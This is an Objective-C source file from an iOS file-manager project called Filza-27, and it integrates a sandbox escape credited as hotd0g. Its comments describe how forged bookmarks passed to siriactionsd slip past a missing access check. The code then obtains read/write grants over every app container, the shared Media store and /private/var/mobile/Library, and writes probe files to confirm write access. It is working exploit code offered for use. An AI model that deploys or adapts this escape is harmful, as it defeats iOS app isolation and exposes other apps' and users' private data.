//
//  SandboxEscape.m
//  Filza-27
//
//  Bridges the hotd0g sandbox escape into the Filza-27 framework.
//
//  hotd0g (iOS 15.0 - 27.3) by Simon Munch (@lostfnm):
//    A missing VCAccessSpecifier check in siriactionsd's
//    -resolveBookmarkData:completion: lets a caller hand it a forged bookmark.
//    The FileProvider identifier inside that bookmark is trusted without the
//    HMAC being re-checked, so the provider/item components can be swapped for
//    one that resolves through PhotosFileProvider (path traversal into
//    Containers/Media) or LocalStorage (fid=<inode>).
//
//  blobswap (iOS 17.0 - 27.3) by roooot (@rooootdev) is the compact variant
//    that forges the fp:/<blob>/com.apple.mobileslideshow.PhotosFileProvider//..
//    identifier. It is the same primitive used here.
//
//  Both are distributed under the GNU GPL v3; see the respective repositories:
//    https://github.com/lostfnm/hotd0g
//    https://github.com/rooootdev/blobswap
//

#import "SandboxEscape.h"
#import "Hotd0gShim.h"

#import <Foundation/Foundation.h>
#import <sys/stat.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <string.h>
#import <stdarg.h>

static NSString *const kFilza27Data    = @"/private/var/mobile/Containers/Data";
static NSString *const kFilza27Shared  = @"/private/var/mobile/Containers/Shared";
static NSString *const kFilza27Media   = @"/private/var/mobile/Media";
static NSString *const kFilza27Library = @"/private/var/mobile/Library";

// -100 = not run yet, negative = hard failure, 0-4 = roots granted.
static int gFilza27EscapeResult = -100;

static void F27Log(NSString *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    fprintf(stdout, "[Filza-27] %s\n", line.UTF8String ?: "");
    fflush(stdout);
    NSLog(@"[Filza-27] %@", line);
}

#pragma mark - probes

bool filza27_path_accessible(const char *path) {
    if (!path) return false;
    struct stat st;
    if (lstat(path, &st) != 0) return false;
    return (access(path, R_OK) == 0) && (access(path, W_OK) == 0);
}

bool filza27_supports_sandbox_escape(void) {
    // The escape targets iOS 15.0 - 27.3. There is no reliable entitlement or
    // model gate, so version alone decides. The legacy tfp0 path is < iOS 13.
    NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
    return v.majorVersion >= 15;
}

#pragma mark - single-root grant

static int GrantPhotosRoot(NSString *path);
static int GrantFidRoot(NSString *path);

// Create, write and remove a probe file in `path`. Returns YES only when all
// three steps succeed, proving the grant is read/write and not read-only.
static BOOL ProbeReadWrite(NSString *path) {
    NSString *probe = [path stringByAppendingPathComponent:@".filza27_rw_probe"];
    const char *p = probe.fileSystemRepresentation;
    int fd = open(p, O_CREAT | O_WRONLY | O_TRUNC, 0600);
    if (fd < 0) {
        F27Log(@"R/W     %@ -> WRITE FAILED (errno %d: %s)", path, errno, strerror(errno));
        return NO;
    }
    const char *payload = "filza27";
    ssize_t n = write(fd, payload, strlen(payload));
    close(fd);
    int saved = errno;
    unlink(p);
    if (n == (ssize_t)strlen(payload)) {
        F27Log(@"R/W     %@ -> OK (read+write)", path);
        return YES;
    }
    F27Log(@"R/W     %@ -> WRITE FAILED (errno %d: %s)", path, saved, strerror(saved));
    return NO;
}

// The PhotosFileProvider traversal hands back a read-only token for some
// targets (siriactionsd decides via -wf_fileIsWritable). When the probe fails,
// re-grant the same path through LocalStorage fid=<inode>, which comes back
// read/write, and probe again.
static BOOL EnsureReadWrite(NSString *path) {
    if (ProbeReadWrite(path)) return YES;
    F27Log(@"read-only token for %@, retrying through LocalStorage fid=", path);
    if (GrantFidRoot(path) == 0) {
        return ProbeReadWrite(path);
    }
    return NO;
}

static int GrantPhotosRoot(NSString *path) {
    NSDictionary *r = hd_photos_grant(path);
    BOOL ok = [r[@"ok"] boolValue];
    F27Log(@"Photos  %@ -> %@ resolved=%@", path, ok ? @"OK" : @"FAIL",
           r[@"url"] ?: (r[@"error"] ?: @"?"));
    return ok ? 0 : -3;
}

static int GrantFidRoot(NSString *path) {
    // Populate a bounded inode snapshot first. Without it BuildInoMap's own
    // (bounded) fallback runs; priming keeps the walk on the fast path.
    hd_inode_sweep(32768, 3.0);

    NSDictionary *r = hd_fid_grant(path);
    BOOL ok = [r[@"ok"] boolValue];
    F27Log(@"fid=    %@ -> %@ ino=%@ resolved=%@", path, ok ? @"OK" : @"FAIL",
           r[@"ino"] ?: @"?", r[@"resolved"] ?: (r[@"detail"] ?: @"?"));
    return ok ? 0 : -4;
}

#pragma mark - public entry

int filza27_sandbox_grant(const char *path) {
    if (!path) return -1;
    NSString *p = [NSString stringWithUTF8String:path];
    if (p.length == 0) return -1;

    NSString *mediaRoot      = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";

    NSDictionary *c = hd_connect();
    if (![c[@"ok"] boolValue]) {
        F27Log(@"connect to VoiceShortcuts failed: %@", c[@"error"] ?: @"?");
        return -2;
    }

    // Media and Containers are reachable through the PhotosFileProvider
    // traversal. Anything else has to go through LocalStorage fid=<inode>.
    if ([p isEqualToString:mediaRoot] ||
        [p hasPrefix:[mediaRoot stringByAppendingString:@"/"]] ||
        [p hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        return GrantPhotosRoot(p);
    }
    return GrantFidRoot(p);
}

int filza27_last_escape_result(void) {
    return gFilza27EscapeResult;
}

int filza27_sandbox_escape(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        gFilza27EscapeResult = 0;

        NSDictionary *c = hd_connect();
        if (![c[@"ok"] boolValue]) {
            F27Log(@"connect to VoiceShortcuts failed: %@", c[@"error"] ?: @"?");
            gFilza27EscapeResult = -1;
            return;
        }
        F27Log(@"connected: %@", c[@"control"] ?: @"ok");

        // Containers/Data and Containers/Shared are siblings; a grant on each
        // covers every app container, plugin and app group underneath.
        int granted = 0;
        if (GrantPhotosRoot(kFilza27Data)   == 0) granted++;
        if (GrantPhotosRoot(kFilza27Shared) == 0) granted++;

        // The whole shared Media store.
        if (GrantPhotosRoot(kFilza27Media)  == 0) granted++;

        // /private/var/mobile/Library is not inside the Photos grant; reach it
        // by resolving its inode through the LocalStorage provider.
        if (GrantFidRoot(kFilza27Library)   == 0) granted++;

        F27Log(@"escape finished: %d/4 roots accessible", granted);
        gFilza27EscapeResult = granted;

        // Prove the grants are read/write, not just readable. Data and Shared
        // often come back read-only from the Photos route, so fall back to fid=.
        int rw = 0;
        if (EnsureReadWrite(kFilza27Data))    rw++;
        if (EnsureReadWrite(kFilza27Shared))  rw++;
        if (EnsureReadWrite(kFilza27Media))   rw++;
        if (EnsureReadWrite(kFilza27Library)) rw++;
        F27Log(@"read/write probe: %d/4 roots writable", rw);
    });
    return gFilza27EscapeResult;
}
